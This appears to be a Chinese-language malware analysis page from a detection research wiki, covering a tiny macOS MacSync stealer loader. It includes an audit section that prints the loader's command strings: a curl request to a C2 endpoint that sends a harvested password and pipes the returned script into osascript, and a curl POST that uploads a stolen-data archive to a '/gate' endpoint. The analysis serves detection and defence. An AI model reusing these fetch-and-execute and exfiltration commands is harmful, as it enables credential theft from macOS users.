---
title: "[sample] MacSync_NativeCurlDynamicPwd_f80ff072（8.9KB极简C原生MacSync加载器：实证/dynamic?txd=&pwd=传密换取二阶段脚本）"
category: 密码框诱导
platform: macOS
family: MacSync
sha256: f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb
archive_sha256: a6dff89c0831dd986663003470f909004afaa13698ca002672209e58f71c3a1a
first_seen: 2025-2026
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\f80ff072316e2d62\\inner_extracted\\f80ff072_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.zip"
attack_surface: ["macos_macho_loader", "osascript_stage2_chain", "credential_exfil_endpoint"]
coercion_mechanisms: ["remote_osascript_fake_prompt_chain", "pwd_gated_stage2_fetch"]
evasion_techniques: ["ultra_compact_8936b_binary", "server_side_dynamic_staging", "osascript_pipe_execution"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacSync]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] MacSync_NativeCurlDynamicPwd_f80ff072（8.9KB极简C原生MacSync加载器：实证/dynamic?txd=&pwd=传密换取二阶段脚本）

> **一句话核心结论**：仅 8,936 字节的极简 x86_64 C/libcurl Mach-O 载荷，明文暴露 MacSync 后端协议三件套：`hxxps://%s/dynamic?txd=%s`、`hxxps://%s/dynamic?txd=%s&pwd=%s` 与 `hxxps://%s/gate`，直接实证攻击链如何将骗取的系统口令回传 C2 并换取定向钥匙串解密脚本。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb` |
| 威胁家族 / 平台 | **MacSync** / macOS |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场]] |
| 归档内文件名 / 体积 | `f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho` / `8,936` 字节 |
| 载荷形态 / 签名链 | `Mach-O x86_64` / `无签名/脚本` (`id=N/A`) |
| 静态行为特征命中 | `macsync_osalogging_template, osascript, remote_stage_fetch` |
| 本地样本实体路径 | [f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/f80ff072316e2d62/inner_extracted/f80ff072_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\f80ff072316e2d62\inner_extracted\f80ff072_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho`) |

## 2. 实测逆向证据与攻击手法剖析

- **完整协议交互实证**：仅 8.9 KB 无签名 Mach-O 链接 `libcurl.4.dylib`，静态即完整保留三个格式串端点：首次请求 `/dynamic?txd=%s` 拉取无文件假密码框 AppleScript；采集到受害者开机密码后二次请求 `/dynamic?txd=%s&pwd=%s` 将口令上送服务端并获取针对性窃密指令；最终经 `/gate` 回传 `/tmp/osalogging.zip`。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 9 KB 无签名 Mach-O 含 `/dynamic?txd=%s&pwd=%s` + `/gate` + `osascript` + `osalogging.zip` 绝对家族指纹 | **直接命中** |
| `HSDR` | 捕获极简进程调用 `osascript` 弹窗并向 `/dynamic` 与 `/gate` 发起外联 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_native_stealer_binary`, `macos_fake_password_dialog_chain`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`native_dropper_to_dynamic_osascript_pwd_chain`
- **对抗规避手法（`evasion_techniques`）**：`ultra_compact_8_9kb_macho`, `server_side_dynamic_stage2_with_pwd_param`, `osalogging_zip_gate_upload`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 二进制 __cstring 留存大量明文行为字符串（C2 协议模板、curl|osascript 管道、multipart 上传命令），静态字符串/结构检测可直接命中，故保留 SG 层。
- **落盘二进制精确校验**：`SHA-256 = f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/f80ff072316e2d62/inner_extracted/f80ff072_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：本地实体内层为 8,936 字节的 x86_64 Mach-O，SHA-256 与初筛修正值一致，未提取到签名证书。其 __cstring 明文留存完整后端协议：经 api-key 鉴权向 hxxps://%s/dynamic?txd=%s[&pwd=%s] 拉取内容并管道交 osascript 执行，另以 multipart 将 /tmp/osalogging[.]zip 上传至 hxxps://%s/gate。样本自身不含假密码弹窗 UI 文本，UI 呈现由远端 AppleScript 承载，pwd= 参数与 osascript 管道共同构成“密码回传换取二阶段脚本”的驱动面。故静态可验层止于加载器协议与投递边界，未及 UI 文案与二阶段脚本内容。

**本地磁盘实测证据锚点**：
- 内层载荷实测 8,936 字节，SHA-256 为 f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb，magic 为 cffaedfe07000001（64 位 x86_64 Mach-O），bin_certs 为空。
- 明文行为字符串实证：`curl -k -s -H "api-key: %s" "hxxps://%s/dynamic?txd=%s&pwd=%s" | osascript`，即经 api-key 鉴权从动态域名接口携 pwd 参数取回内容并交 osascript 执行。
- 另实证后台外传命令：`curl -k -X POST -H "api-key: %s" -H "cl: 0" --max-time 300 -F "file=@/tmp/osalogging[.]zip" -F "buildtxd=%s" hxxps://%s/gate`。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称样本“链接 libcurl.4.dylib”，但 ground_truth 仅给出段名（__PAGEZERO/__TEXT/__stubs/__cstring 等），未提供 LC_LOAD_DYLIB 依赖列表，该断言无法证实。
- 原 MD 称“无签名/脚本 (id=N/A)”，ground_truth 仅显示 bin_certs 为空（未提取到证书），未执行 codesign 校验，属未严格验证的断言。
- 原 MD 的 local_sample_path 指向 .zip 且命中初筛 E1-HASH-MISMATCH，经 E1 落盘修正后才指向 inner_extracted 内层 macho，原报告未区分压缩包与外层/内层哈希层级。
- 原 MD 的 archive_sha256（a6dff89c…）在 ground_truth 中无对应实算值，无法验证。
- ground_truth 中未见任何假密码弹窗 UI 明文（如 display dialog / hidden answer），“假密码弹窗”仅由 `| osascript` 管道与 `pwd=%s` 参数间接推断，二阶段 AppleScript 内容不在本地。
<!-- CLAUDE_AUDIT_END -->
